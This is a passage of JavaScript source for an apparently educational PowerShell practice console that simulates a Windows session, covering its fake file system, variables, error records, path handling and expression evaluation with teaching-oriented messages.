    opts = opts || {};
    this.user = opts.user || 'Test';
    this.home = 'C:\\Users\\' + this.user;
    this.vars = {};
    this.fs = makeFs();
    if (!this.fs[this.home.toLowerCase()]) this.fs[this.home.toLowerCase()] = { type: 'dir', path: this.home, mtime: daysAgo(30, 9), ctime: daysAgo(200, 9) };
    var self0 = this;
    if (opts.files) Object.keys(opts.files).forEach(function (fp) {
      var now = daysAgo(1, 14);
      self0.fs[fp.toLowerCase()] = { type: 'file', path: fp, content: opts.files[fp], mtime: now, ctime: now };
    });
    this.services = makeServices();
    this.processes = makeProcesses();
    this.certs = makeCerts();
    this.userCerts = [{ __type: 'Cert', Thumbprint: 'C0DE51C0DE51C0DE51C0DE51C0DE51C0DE51C0DE', Subject: 'CN=Test (Lab code signing)', Issuer: 'CN=Lab Issuing CA',
      NotBefore: daysAgo(90, 9), NotAfter: (function () { var d = new Date(); d.setDate(d.getDate() + 275); return d; })(), HasPrivateKey: true, FriendlyName: 'Lab code signing',
      SerialNumber: '61000000C0DE0001', EnhancedKeyUsageList: '{Code Signing (1.3.6.1.5.5.7.3.3)}', __codeSigning: true }];
    this.cwd = opts.cwd || 'C:\\Lab\\Scripts';
    this.out = [];
    this.lastExit = 0;
    this.depth = 0;
    this.resetVars();
  }
  Session.prototype.resetVars = function () {
    var v = this.vars;
    v['true'] = true; v['false'] = false; v['null'] = null;
    v['env:computername'] = COMPUTER; v['env:username'] = this.user; v['env:userdomain'] = 'LAB'; v['env:windir'] = 'C:\\Windows';
    v['env:temp'] = this.home + '\\AppData\\Local\\Temp'; v['env:path'] = 'C:\\Windows\\system32;C:\\Windows;C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\';
    v['env:userprofile'] = this.home; v['env:os'] = 'Windows_NT'; v['env:processor_architecture'] = 'AMD64'; v['env:programfiles'] = 'C:\\Program Files';
    var ver = { __type: 'Version', Major: 5, Minor: 1, Build: 20348, Revision: 2849 };
    v['psversiontable'] = (function () {
      var h = newHash(); var add = function (k, val) { h.__data[k.toLowerCase()] = val; h.__keys[k.toLowerCase()] = k; };
      add('PSVersion', ver); add('PSEdition', 'Desktop'); add('PSCompatibleVersions', '{1.0, 2.0, 3.0, 4.0...}'); add('BuildVersion', '10.0.20348.2849');
      add('CLRVersion', '4.0.30319.42000'); add('WSManStackVersion', '3.0'); add('PSRemotingProtocolVersion', '2.3'); add('SerializationVersion', '1.1.0.1');
      return h;
    })();
    v['home'] = this.home;
    v['host'] = this.hostObj();
    v['profile'] = this.home + '\\Documents\\WindowsPowerShell\\Microsoft.PowerShellISE_profile.ps1';
    v['pid'] = 4812; v['pshome'] = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0'; v['error'] = [];
  };

  // ---- output ----
  Session.prototype.emitText = function (text, cls) { this.out.push({ text: text, cls: cls || 'out' }); };
  Session.prototype.warn = function (msg) { this.emitText('WARNING: ' + msg, 'warn'); };
  function errCategory(msg) {
    if (/Cannot find path|does not exist|was not found|Cannot find/i.test(msg)) return ['ObjectNotFound', 'ItemNotFoundException', 'PathNotFound'];
    if (/Access (to the path .*)?is denied|not authorized|unauthorized|elevated/i.test(msg)) return ['PermissionDenied', 'UnauthorizedAccessException', 'PermissionDenied'];
    if (/Cannot validate argument|Cannot process argument transformation|does not belong to the set/i.test(msg)) return ['InvalidData', 'ParameterBindingValidationException', 'ParameterArgumentValidationError'];
    if (/missing mandatory parameters|parameter cannot be found|positional parameter/i.test(msg)) return ['InvalidArgument', 'ParameterBindingException', 'NamedParameterNotFound'];
    if (/not recognized as the name/i.test(msg)) return ['ObjectNotFound', 'CommandNotFoundException', 'CommandNotFoundException'];
    return ['OperationStopped', 'RuntimeException', 'RuntimeException'];
  }
  Session.prototype.makeErrorRecord = function (msg, opts) {
    opts = opts || {};
    var bare = String(msg).replace(/^[A-Za-z]+-[A-Za-z]+ : /, '');
    var cmdm = /^([A-Za-z]+-[A-Za-z]+) : /.exec(String(msg));
    var cmd = opts.command || (cmdm ? cmdm[1] : this.currentCmd || '');
    var cat = errCategory(bare);
    if (opts.thrown) cat = ['OperationStopped', 'RuntimeException', bare];
    var target = opts.target !== undefined ? opts.target : (/'([^']+)'/.exec(bare) || [])[1] || null;
    var line = this.currentLine || '';
    return { __type: 'ErrorRecord', __msg: msg,
      Exception: { __type: 'Exception', Message: bare, GetType: cat[1] },
      CategoryInfo: { __type: 'ErrorCategoryInfo', Category: cat[0], Activity: cmd, Reason: cat[1], TargetName: target === null ? '' : toStr(target), TargetType: target === null ? '' : 'String',
        __str: cat[0] + ': (' + (target === null ? '' : toStr(target) + ':String') + ') [' + cmd + '], ' + cat[1] },
      FullyQualifiedErrorId: opts.thrown ? bare : cat[2] + (cmd ? ',' + cmd : ''),
      TargetObject: target,
      InvocationInfo: { __type: 'InvocationInfo', MyCommand: cmd, ScriptLineNumber: 1, Line: line, PositionMessage: 'At line:1 char:1\n+ ' + line },
      ScriptStackTrace: (this.fnStack && this.fnStack.length ? this.fnStack.slice().reverse().map(function (f) { return 'at ' + f + ', <No file>: line 1'; }).join('\n') + '\n' : '') + 'at <ScriptBlock>, <No file>: line 1' };
  };
  Session.prototype.nonTerm = function (msg, ctx) {
    if (!ctx && this.currentCtx) ctx = this.currentCtx;
    else if (ctx && this.currentCtx && !ctx.errorAction) { ctx.errorAction = this.currentCtx.errorAction; if (!ctx.errorVariable) ctx.errorVariable = this.currentCtx.errorVariable; }
    var ea = ctx && ctx.errorAction ? ctx.errorAction.toLowerCase() : toStr(this.getVar('erroractionpreference') || 'Continue').toLowerCase();
    ea = { '0': 'silentlycontinue', '1': 'stop', '2': 'continue', '3': 'inquire', '4': 'ignore' }[ea] || ea;
    this.errCount = (this.errCount || 0) + 1;
    var rec = this.makeErrorRecord(msg, { target: ctx && ctx.target !== undefined ? ctx.target : undefined });
    this.vars['error'].unshift(rec);
    if (ctx && ctx.errorVariable) { var ev = this.vars[ctx.errorVariable.toLowerCase()]; if (!isArr(ev)) ev = []; ev.push(rec); this.vars[ctx.errorVariable.toLowerCase()] = ev; }
    if (ea === 'ignore') this.vars['error'].shift();
    if (ea === 'stop') { var se = new PSError(msg); se.recorded = rec; throw se; }
    if (ea === 'inquire') ea = 'continue';
    if (ea !== 'silentlycontinue' && ea !== 'ignore') this.emitText(msg, 'err');
  };

  // ---- paths ----
  Session.prototype.resolvePath = function (p) {
    p = toStr(p).replace(/\//g, '\\');
    if (/^~/.test(p)) p = this.home + p.substr(1);
    if (/^[A-Za-z]:\\?$/.test(p)) return p.charAt(0).toUpperCase() + ':\\';
    if (/^(cert|env|hklm|hkcu|function|variable|alias):/i.test(p)) return p;
    if (/^\\\\/.test(p)) return p;
    var full;
    if (/^[A-Za-z]:\\/.test(p)) full = p; else if (p.charAt(0) === '\\') full = 'C:' + p; else full = this.cwd.replace(/\\$/, '') + '\\' + p;
    var parts = full.split('\\'), outp = [];
    parts.forEach(function (s, i) { if (s === '' && i > 0) return; if (s === '.') return; if (s === '..') { if (outp.length > 1) outp.pop(); return; } outp.push(s); });
    var res = outp.join('\\');
    if (/^[A-Za-z]:$/.test(res)) res += '\\';
    return res.charAt(0).toUpperCase() + res.substr(1);
  };
  Session.prototype.node = function (p) { return this.fs[this.resolvePath(p).toLowerCase()] || null; };
  Session.prototype.parentOf = function (p) { var i = p.lastIndexOf('\\'); if (i <= 2) return p.substr(0, 3); return p.substr(0, i); };
  Session.prototype.leafOf = function (p) { var i = p.lastIndexOf('\\'); return p.substr(i + 1); };
  Session.prototype.children = function (dirPath) {
    var pre = dirPath.toLowerCase().replace(/\\$/, '') + '\\', out = [], fs = this.fs;
    Object.keys(fs).forEach(function (k) { if (k.indexOf(pre) === 0 && k.length > pre.length && k.substr(pre.length).indexOf('\\') < 0) out.push(fs[k]); });
    out.sort(function (a, b) { if (a.type !== b.type) return a.type === 'dir' ? -1 : 1; return a.path.toLowerCase() < b.path.toLowerCase() ? -1 : 1; });
    return out;
  };
  Session.prototype.itemObj = function (nd) {
    var self = this;
    if (nd.type === 'dir') {
      return { __type: 'DirectoryInfo', Mode: 'd-----', LastWriteTime: nd.mtime, Name: this.leafOf(nd.path) || nd.path, FullName: nd.path,
        Parent: this.leafOf(this.parentOf(nd.path)), CreationTime: nd.ctime, Exists: true, PSIsContainer: true, __parent: this.parentOf(nd.path) };
    }
    var name = this.leafOf(nd.path), dot = name.lastIndexOf('.');
    return { __type: 'FileInfo', Mode: '-a----', LastWriteTime: nd.mtime, Length: nd.size !== undefined ? nd.size : nd.content.length, Name: name, FullName: nd.path,
      Extension: dot >= 0 ? name.substr(dot) : '', BaseName: dot >= 0 ? name.substr(0, dot) : name, DirectoryName: self.parentOf(nd.path), CreationTime: nd.ctime,
      Exists: true, PSIsContainer: false, __parent: self.parentOf(nd.path) };
  };
  Session.prototype.globNodes = function (path) {
    var full = this.resolvePath(path);
    if (!/[*?]/.test(full)) { var n = this.fs[full.toLowerCase()]; return n ? [n] : []; }
    var dirp = this.parentOf(full), leaf = this.leafOf(full), re = wildToRe(leaf);
    if (!this.fs[dirp.toLowerCase()]) return [];
    return this.children(dirp).filter(function (c) { return re.test(c.path.substr(c.path.lastIndexOf('\\') + 1)); });
  };
  Session.prototype.writeFile = function (path, content, append) {
    var full = this.resolvePath(path), parent = this.parentOf(full);
    if (!this.fs[parent.toLowerCase()]) throw new PSError("Could not find a part of the path '" + full + "'.");
    var ex = this.fs[full.toLowerCase()];
    if (ex && ex.type === 'dir') throw new PSError("Access to the path '" + full + "' is denied.");
    var now = new Date();
    if (ex && append) { ex.content += content; ex.size = undefined; ex.mtime = now; }
    else this.fs[full.toLowerCase()] = { type: 'file', path: full, content: content, mtime: now, ctime: ex ? ex.ctime : now };
  };

  // ======================================================================
  //  Evaluation
  // ======================================================================
  Session.prototype.getVar = function (name) {
    var k = name.toLowerCase();
    if (/^(script|global|local|private):/.test(k)) { var gk = k.replace(/^[a-z]+:/, ''); if (/^(script|global):/.test(k) && this.rootVars) return gk in this.rootVars ? this.rootVars[gk] : null; k = gk; }
    if (k === '?') return this.lastOk !== false;
    if (/^using:/.test(k)) { var uk = k.substr(6), uv = this.usingVars || this.vars; return uk in uv ? uv[uk] : null; }
    if (k === '_' || k === 'psitem') return this.vars['_'];
    if (k === 'lastexitcode') return this.lastExit;
    if (/^function:/.test(k)) { var fdef = this.functions && this.functions[k.substr(9)]; if (!fdef) return null; return { __type: 'ScriptBlock', body: (fdef.params && fdef.params.length ? [{ t: 'param', params: fdef.params }] : []).concat(fdef.body || []), __src: true }; }
    if (k === 'pwd') return this.cwd;
    if (k in this.vars) return this.vars[k];
    if (k.indexOf('env:') === 0) return null;
    return null;
  };
  Session.prototype.setVar = function (name, val) {
    var k = name.toLowerCase();
    if (k === 'psitem') k = '_';
    if (k === 'null') return;
    if (k === 'true' || k === 'false') throw new PSError('Cannot overwrite variable ' + name + ' because it is read-only or constant.');
    if (/^(script|global):/.test(k)) { (this.rootVars || this.vars)[k.replace(/^[a-z]+:/, '')] = val; return; }
    if (/^(local|private):/.test(k)) k = k.replace(/^[a-z]+:/, '');
    this.vars[k] = val;
  };

  Session.prototype.expandString = function (s) {
    var self = this, out = '', i = 0;
    while (i < s.length) {
      var c = s[i];
      if (c === '`' && i + 1 < s.length) {
        var e = s[i + 1]; out += ({ n: '\n', t: '\t', r: '', '0': '', a: '', '`': '`', '$': '$', '"': '"' }[e] !== undefined ? { n: '\n', t: '\t', r: '', '0': '', a: '', '`': '`', '$': '$', '"': '"' }[e] : e); i += 2; continue;
      }
      if (c === '"' && s[i + 1] === '"') { out += '"'; i += 2; continue; }
      if (c === '$' && s[i + 1] === '(') {
        var depth = 1, j = i + 2;
        while (j < s.length && depth > 0) { if (s[j] === '(') depth++; else if (s[j] === ')') depth--; if (depth > 0) j++; }
        var inner = s.substring(i + 2, j);
        var val = self.runSub(inner);
        out += toStr(unwrap(val)); i = j + 1; continue;
      }
      if (c === '$' && s[i + 1] === '{') {
        var close = s.indexOf('}', i + 2);
        if (close > 0) { out += toStr(self.getVar(s.substring(i + 2, close))); i = close + 1; continue; }
      }
      if (c === '$') {
        var m = /^\$([A-Za-z_][A-Za-z0-9_]*(?::[A-Za-z_][A-Za-z0-9_]*)?|_)/.exec(s.substring(i));
        if (m) { out += toStr(self.getVar(m[1])); i += m[0].length; continue; }
      }
      out += c; i++;
    }
    return out;
  };
  Session.prototype.runSub = function (code) {
    var stmts = new Parser(tokenize(code)).parseProgram();
    var res = [];
    for (var i = 0; i < stmts.length; i++) {
      try { res = res.concat(toArr(this.execStmtCollect(stmts[i]))); }
      catch (ex) { if (ex instanceof ExitSignal || ex instanceof ReturnSignal) ex.partial = res.concat(ex.partial || []); throw ex; }
    }
    return res;
  };

  Session.prototype.evalExpr = function (e) {
    var self = this;
    switch (e.t) {
      case 'num': return e.v;
      case 'bool': return e.v;
      case 'str':
        if (e.bare && /^\$?true$/i.test(e.v)) return e.v.charAt(0) === '$' ? true : e.v;
        return e.expand ? this.expandString(e.v) : e.v;
      case 'var': return this.getVar(e.name);
      case 'paren': return unwrap(this.execPipeline(e.p.t === 'pipe' ? e.p : e.p));
      case 'sub': return unwrap(this.execBody(e.body));
      case 'arrsub': return flat(this.execBody(e.body));
      case 'array': return e.items.map(function (x) { return self.evalExpr(x); });
      case 'range': {
        var a = Math.round(Number(this.evalExpr(e.a))), b = Math.round(Number(this.evalExpr(e.b))), r = [];
        if (isNaN(a) || isNaN(b)) throw new PSError('A range needs two numbers, like 1..5.');
        if (Math.abs(b - a) > 100000) throw new PSError('That range is too big for the practice console.');
        if (a <= b) for (var i = a; i <= b; i++) r.push(i); else for (var j = a; j >= b; j--) r.push(j);
        return r;
      }
      case 'hash': {
        var h = newHash();
        e.pairs.forEach(function (p) { var v = self.evalPipeValue(p.v), key = p.kvar ? toStr(self.getVar(p.kvar)) : p.k; h.__data[key.toLowerCase()] = v; h.__keys[key.toLowerCase()] = key; });
        return h;
      }
      case 'sb': return { __type: 'ScriptBlock', body: e.body, __src: true };
      case 'neg': { var nv = this.evalExpr(e.e); return -Number(nv); }
      case 'not': return !truthy(this.evalExpr(e.e));
      case 'member': {
        if (e.dyn) return getProp(this.evalExpr(e.o), toStr(this.getVar(e.dyn)));
        var o = this.evalExpr(e.o);
        if (o && o.__type === 'Typelit') return this.staticMember(o.Name, e.name);
        return getProp(o, e.name);
      }
      case 'index': {
        var obj = this.evalExpr(e.o), idx = this.evalExpr(e.i);
        if (obj && obj.__hash) { var hv = obj.__data[toStr(idx).toLowerCase()]; return hv === undefined ? null : hv; }
        if (typeof obj === 'string') obj = obj.split('');
        if (!isArr(obj)) obj = toArr(obj);
        if (isArr(idx)) return idx.map(function (k) { var kk = Number(k); return obj[kk < 0 ? obj.length + kk : kk]; });
        var n = Number(idx); var v = obj[n < 0 ? obj.length + n : n]; return v === undefined ? null : v;
      }
      case 'call': return this.callMethod(e);
      case 'scall': {
        var smv = this.staticMember(e.type, e.name);
        if (!smv || smv.__type !== 'StaticMethod') throw new PSError('[' + e.type + ']::' + e.name + ' is not a method.');
        return smv.fn.apply(null, e.args.map(function (a) { return self.evalExpr(a); }));
      }
      case 'static': return this.staticMember(typeof e.type === 'string' ? e.type : toStr(this.evalExpr(e.type)), e.name);
      case 'typelit': return { __type: 'Typelit', Name: e.type };
      case 'cast': return this.cast(e.type, this.evalExpr(e.e));
      case 'bin': return this.evalBin(e);
    }
    throw new PSError('That expression is not supported in the practice console.', 'unsupported');
  };
  Session.prototype.evalPipeValue = function (p) {
    if (p.t === 'pipe' && p.elems.length === 1 && p.elems[0].t === 'expr' && !p.redirect) return this.evalExpr(p.elems[0].e);
    if (p.t === 'pipe') return unwrap(this.execPipeline(p));
    return this.evalExpr(p);
  };

  Session.prototype.cast = function (type, v) {
    var t = type.toLowerCase().replace(/^system\./, '');
    if (t === 'int' || t === 'int32' || t === 'long' || t === 'int64') { var n = Number(toStr(v).replace(/,/g, '')); if (isNaN(n)) throw new PSError('Cannot convert value "' + toStr(v) + '" to type "System.Int32".'); return Math.round(n); }
    if (t === 'double' || t === 'decimal' || t === 'single' || t === 'float') { var d = Number(v); if (isNaN(d)) throw new PSError('Cannot convert value "' + toStr(v) + '" to type "System.Double".'); return d; }
    if (t === 'string') return toStr(v);
    if (t === 'bool' || t === 'boolean') return truthy(v);
    if (t === 'datetime') { if (isDate(v)) return v; var dt = new Date(toStr(v)); if (isNaN(dt)) throw new PSError('Cannot convert value "' + toStr(v) + '" to type "System.DateTime".'); return dt; }
    if (t === 'array' || t === 'object[]' || t === 'string[]' || t === 'int[]') return toArr(v);
    if (t === 'pscustomobject') {
      if (v && v.__hash) { var o = { __type: 'PSCustomObject' }; Object.keys(v.__data).forEach(function (k) { o[v.__keys[k]] = v.__data[k]; }); return o; }
      return v;
    }
    if (t === 'ordered') { if (v && v.__hash) v.__ordered = true; return v; }
    if (t === 'hashtable') return v;
    if (t === 'security.principal.windowsprincipal') return { __type: 'Principal', Identity: v };
    if (t === 'math') return v;
    return v;
  };
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, ''), n = name.toLowerCase();
    if (t === 'math') {
      var fns = { round: function (x, d) { var p = Math.pow(10, d || 0); return Math.round(Number(x) * p) / p; }, floor: Math.floor, ceiling: Math.ceil, abs: Math.abs,
        max: Math.max, min: Math.min, sqrt: Math.sqrt, pow: Math.pow, truncate: Math.trunc };
      if (fns[n]) return { __type: 'StaticMethod', fn: fns[n] };
      if (n === 'pi') return Math.PI;
    }
    if (t === 'datetime' && n === 'now') return new Date();
    if (t === 'datetime' && n === 'today') { var d = new Date(); d.setHours(0, 0, 0, 0); return d; }
    if (t === 'environment' && n === 'machinename') return COMPUTER;
    if (t === 'environment' && n === 'osversion') return { __type: 'OSVersion', Platform: 'Win32NT', ServicePack: '', Version: { __type: 'Version', Major: 10, Minor: 0, Build: 20348, Revision: 0 }, VersionString: 'Microsoft Windows NT 10.0.20348.0' };
    if (t === 'environment' && n === 'version') return { __type: 'Version', Major: 4, Minor: 0, Build: 30319, Revision: 42000 };
    if (t === 'environment' && n === 'username') return this.user;
    if (t === 'security.principal.windowsidentity' && n === 'getcurrent') { var uname = 'LAB\\' + this.user; return { __type: 'StaticMethod', fn: function () { return { __type: 'Identity', Name: uname, IsAuthenticated: true }; } }; }
    if (t === 'security.principal.windowsbuiltinrole') return name;
    if (t === 'io.file' && n === 'exists') { var s = this; return { __type: 'StaticMethod', fn: function (p) { var nd = s.node(p); return !!(nd && nd.type === 'file'); } }; }
    if (t === 'io.path' && n === 'combine') return { __type: 'StaticMethod', fn: function () { return Array.prototype.slice.call(arguments).map(toStr).join('\\').replace(/\\\\+/g, '\\'); } };
    if (t === 'string' && n === 'isnullorempty') return { __type: 'StaticMethod', fn: function (x) { return x === null || x === undefined || toStr(x) === ''; } };
    if (t === 'string' && n === 'empty') return '';
    throw new PSError('[' + type + ']::' + name + ' is not available in the practice console.', 'unsupported');
  };
  Session.prototype.callMethod = function (e) {
    var self = this;
    if (e.o.t === 'static' || (e.o.t === 'member' && e.o.o.t === 'typelit')) {
      var sm = this.evalExpr(e.o);
      if (sm && sm.__type === 'StaticMethod') return sm.fn.apply(null, e.args.map(function (a) { return self.evalExpr(a); }));
    }
    var o = this.evalExpr(e.o), n = e.name.toLowerCase();
    var args = e.args.map(function (a) { return self.evalExpr(a); });
    if (o && o.__type === 'PSCmdlet') {
      if (n === 'shouldprocess') {
        var tgt = toStr(args[0]), act = args.length > 1 ? toStr(args[1]) : o.MyInvocation;
        if (truthy(this.getVar('whatifpreference'))) { this.emitText('What if: Performing the operation "' + act + '" on target "' + tgt + '".', 'out'); return false; }
        var rank = { none: 0, low: 1, medium: 2, high: 3 }, imp = rank[toStr(this.getVar('__confirmimpact') || 'Medium').toLowerCase()] || 2;
        var pref = rank[toStr(this.getVar('confirmpreference') || 'High').toLowerCase()];
        if (pref === undefined) pref = 3;
        if (pref > 0 && imp >= pref) {
          this.emitText('Confirm\nAre you sure you want to perform this action?\nPerforming the operation "' + act + '" on target "' + tgt + '".\n[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "Y"):', 'out');
          this.emitText('(Practice console: a real window waits for your answer here. Pretending you typed Y. Add -Confirm:$false to skip the question.)', 'note');
        }
        return true;
      }
      if (n === 'shouldcontinue') {
        this.emitText(toStr(args[1] || 'Confirm') + '\n' + toStr(args[0]) + '\n[Y] Yes  [N] No  [S] Suspend  [?] Help (default is "Y"):', 'out');
        this.emitText('(Practice console: a real window waits for your answer here. Pretending you typed Y.)', 'note');
        return true;
      }
      if (n === 'writeverbose') { if (/^continue$/i.test(toStr(this.getVar('verbosepreference')))) this.emitText('VERBOSE: ' + toStr(args[0]), 'warn'); return null; }
      if (n === 'throwterminatingerror') { var tte = new PSError(args[0] && args[0].__type === 'ErrorRecord' ? args[0].Exception.Message : toStr(args[0])); throw tte; }
    }
    if (o && o.__type === 'ErrorRecord' && n === 'tostring') return o.Exception.Message;
    if (o && o.__type === 'ErrorCategoryInfo' && n === 'tostring') return o.__str;
    if (n === 'gettype') return { __type: 'TypeInfo', Name: typeName(o).split('.').pop().replace(/^CimInstance#.*/, 'CimInstance'), FullName: typeName(o) };
    if (n === 'tostring') { if (isDate(o) && args.length) return fmtDate(o, toStr(args[0])); if (typeof o === 'number' && args.length) return formatOp('{0:' + args[0] + '}', [o]); return toStr(o); }
    if (n === 'equals') return eqVals(o, args[0]);
    if (isDate(o)) {
      var unit = { adddays: 86400000, addhours: 3600000, addminutes: 60000, addseconds: 1000, addmilliseconds: 1 }[n];
      if (unit) return new Date(o.getTime() + Number(args[0]) * unit);
      if (n === 'addmonths') { var d = new Date(o.getTime()); d.setMonth(d.getMonth() + Number(args[0])); return d; }
      if (n === 'addyears') { var d2 = new Date(o.getTime()); d2.setFullYear(d2.getFullYear() + Number(args[0])); return d2; }
      if (n === 'toshortdatestring') return fmtDate(o, 'M/d/yyyy');
      if (n === 'tolongdatestring') return fmtDate(o, 'dddd, MMMM d, yyyy');
      if (n === 'subtract') return isDate(args[0]) ? makeTimeSpan(o - args[0]) : new Date(o - args[0].__ms);
    }
    if (typeof o === 'string') {
      var s = o;
      switch (n) {
        case 'trim': case 'trimstart': case 'trimend': {
          var chs = args.length ? args.map(toStr).join('') : null, cls = chs ? '[' + chs.replace(/[\]\\^-]/g, '\\$&') + ']' : '\\s';
          if (n !== 'trimend') s = s.replace(new RegExp('^' + cls + '+'), '');
          if (n !== 'trimstart') s = s.replace(new RegExp(cls + '+$'), '');
          return s;
        }
        case 'toupper': return s.toUpperCase(); case 'tolower': return s.toLowerCase();
        case 'contains': return s.indexOf(toStr(args[0])) >= 0;
        case 'startswith': return s.indexOf(toStr(args[0])) === 0;
        case 'endswith': return s.length >= toStr(args[0]).length && s.substr(s.length - toStr(args[0]).length) === toStr(args[0]);
        case 'replace': return s.split(toStr(args[0])).join(toStr(args[1]));
        case 'split': { var seps = toStr(args[0] === undefined ? ' ' : args[0]).split(''); var re = new RegExp('[' + seps.map(function (c) { return c.replace(/[\]\\^-]/g, '\\$&'); }).join('') + ']'); return s.split(re); }
        case 'substring': return args.length > 1 ? s.substr(args[0], args[1]) : s.substr(args[0]);
        case 'indexof': return s.indexOf(toStr(args[0]));
        case 'padleft': return pad2(s, args[0], true); case 'padright': return pad2(s, args[0], false);
      }
    }
    if (o && o.__hash) {
      if (n === 'containskey') return Object.prototype.hasOwnProperty.call(o.__data, toStr(args[0]).toLowerCase());
      if (n === 'add') { var k = toStr(args[0]).toLowerCase(); if (o.__data[k] !== undefined) throw new PSError("Item has already been added. Key in dictionary: '" + args[0] + "'"); o.__data[k] = args[1]; o.__keys[k] = toStr(args[0]); return null; }
      if (n === 'remove') { delete o.__data[toStr(args[0]).toLowerCase()]; return null; }
      if (n === 'containsvalue') { var vals = Object.keys(o.__data).map(function (kk) { return o.__data[kk]; }); return vals.some(function (vv) { return eqVals(vv, args[0]); }); }
    }
    if (isArr(o)) {
      if (n === 'contains') return o.some(function (x) { return eqVals(x, args[0], true); });
      if (n === 'where' || n === 'foreach') {
        var sb = args[0]; if (!sb || sb.__type !== 'ScriptBlock') throw new PSError('.' + e.name + '() needs a script block, like .' + e.name + '({ $_ }).');
        var res = [];
        o.forEach(function (item) { var r = self.runBlockWith(sb, item); if (n === 'where') { if (truthy(unwrap(r))) res.push(item); } else res = res.concat(r); });
        return res;
      }
      if (n === 'indexof') { for (var i = 0; i < o.length; i++) if (eqVals(o[i], args[0])) return i; return -1; }
    }
    if (o && o.__type === 'Principal' && n === 'isinrole') return false;
    if (o && o.__type === 'Service' && (n === 'stop' || n === 'start')) { o.Status = n === 'stop' ? 'Stopped' : 'Running'; return null; }
    if (o && o.__type === 'Service' && n === 'refresh') return null;
    if (o && o.__type === 'Cert' && n === 'verify') return o.NotAfter > new Date();
    if (o && o.__type === 'ScriptBlock' && n === 'invoke') return unwrap(this.execBody(o.body));
    throw new PSError("Method invocation failed because [" + typeName(o) + "] does not contain a method named '" + e.name + "'.");
  };
  function pad2(s, w, left) { s = String(s); while (s.length < w) s = left ? ' ' + s : s + ' '; return s; }

  Session.prototype.evalBin = function (e) {
    var self = this, op = e.op;
    if (op === 'and') return truthy(this.evalExpr(e.l)) && truthy(this.evalExpr(e.r));
    if (op === 'or') return truthy(this.evalExpr(e.l)) || truthy(this.evalExpr(e.r));
    if (op === 'xor') return truthy(this.evalExpr(e.l)) !== truthy(this.evalExpr(e.r));
    var l = this.evalExpr(e.l), r = this.evalExpr(e.r);
    var cs = op.charAt(0) === 'c' && op !== 'contains'; if (op.charAt(0) === 'c' && op !== 'contains') op = op.substr(1); else if (op.charAt(0) === 'i' && op !== 'in' && op !== 'is' && op !== 'isnot') op = op.substr(1);
    switch (op) {
      case '+':
        if (isDate(l) && isTimeSpan(r)) return new Date(l.getTime() + r.__ms);
        if (typeof l === 'string') return l + toStr(r);
        if (isArr(l)) return l.concat(isArr(r) ? r : [r]);
        if (l && l.__hash && r && r.__hash) { var h = newHash(); [l, r].forEach(function (x) { Object.keys(x.__data).forEach(function (k) { h.__data[k] = x.__data[k]; h.__keys[k] = x.__keys[k]; }); }); return h; }
        if (l === null) return r;
        return Number(l) + Number(r);
      case '-':
        if (isDate(l) && isDate(r)) return makeTimeSpan(l - r);
        if (isDate(l) && isTimeSpan(r)) return new Date(l.getTime() - r.__ms);
        return Number(l) - Number(r);
      case '*':
        if (typeof l === 'string') return new Array(Math.max(0, Math.round(Number(r))) + 1).join(l);
        return Number(l) * Number(r);
      case '/': { var d = Number(r); if (d === 0) throw new PSError('Attempted to divide by zero.'); return Number(l) / d; }
      case '%': return Number(l) % Number(r);
      case 'eq': case 'ne': case 'gt': case 'ge': case 'lt': case 'le': case 'like': case 'notlike': case 'match': case 'notmatch': {
        var test = function (x) {
          switch (op) {
            case 'eq': return eqVals(x, r, cs); case 'ne': return !eqVals(x, r, cs);
            case 'gt': return cmpVals(x, r) > 0; case 'ge': return cmpVals(x, r) >= 0; case 'lt': return cmpVals(x, r) < 0; case 'le': return cmpVals(x, r) <= 0;
            case 'like': return new RegExp(wildToRe(toStr(r)).source, cs ? '' : 'i').test(toStr(x));
            case 'notlike': return !new RegExp(wildToRe(toStr(r)).source, cs ? '' : 'i').test(toStr(x));
            case 'match': case 'notmatch': {
              var re; try { re = new RegExp(toStr(r), cs ? '' : 'i'); } catch (ex) { throw new PSError('That regular expression pattern is not valid: ' + toStr(r)); }
              var m = re.exec(toStr(x));
              if (m && op === 'match' && !isArr(l)) { var mh = newHash(); m.forEach(function (g, gi) { mh.__data[String(gi)] = g; mh.__keys[String(gi)] = String(gi); }); if (m.groups) Object.keys(m.groups).forEach(function (gn) { mh.__data[gn.toLowerCase()] = m.groups[gn]; mh.__keys[gn.toLowerCase()] = gn; }); self.vars['matches'] = mh; }
              return op === 'match' ? !!m : !m;
            }
          }
        };
        if (isArr(l)) return l.filter(test);
        return test(l);
      }
      case 'contains': return toArr(l).some(function (x) { return eqVals(x, r); });
      case 'notcontains': return !toArr(l).some(function (x) { return eqVals(x, r); });
      case 'in': return toArr(r).some(function (x) { return eqVals(x, l); });
      case 'notin': return !toArr(r).some(function (x) { return eqVals(x, l); });
      case 'replace': {
        var r2 = toStr(this.evalExpr(e.r2)), re2;
        try { re2 = new RegExp(toStr(r), 'gi'); } catch (ex2) { throw new PSError('That regular expression pattern is not valid: ' + toStr(r)); }
        var rep = r2.replace(/\$\{(\w+)\}/g, function (m0, g) { return /^\d+$/.test(g) ? '$' + g : '$<' + g + '>'; }).replace(/\$0/g, '$&');
        var f = function (x) { return toStr(x).replace(re2, rep); };
        return isArr(l) ? l.map(f) : f(l);
      }
      case 'join': return toArr(l).map(toStr).join(toStr(r));
      case 'split': { var re3; try { re3 = new RegExp(toStr(r), 'i'); } catch (ex3) { re3 = toStr(r); } return toStr(l).split(re3); }
      case 'f': return formatOp(toStr(l), r);
      case 'is': return typeName(l).toLowerCase().indexOf(toStr(r && r.Name || r).toLowerCase().replace(/^system\./, '')) >= 0;
    }
    throw new PSError("The operator -" + e.op + " is not supported in the practice console.", 'unsupported');
  };

  // ---- statements ----
  Session.prototype.execBody = function (stmts) {
    var res = [];
    for (var i = 0; i < stmts.length; i++) {
      var before = this.errCount || 0;
      try { res = res.concat(toArr(this.execStmtCollect(stmts[i]))); }
      catch (ex) {
        if (ex instanceof PSError) { ex.partial = res.concat(ex.partial || []); this.lastOk = false; }
        else if (ex instanceof BreakSignal || ex instanceof ContinueSignal || ex instanceof ReturnSignal || ex instanceof ExitSignal) ex.partial = res.concat(ex.partial || []);
        throw ex;
      }
      if (stmts[i].t === 'pipe') this.lastOk = (this.errCount || 0) === before;
    }
    return res;
  };
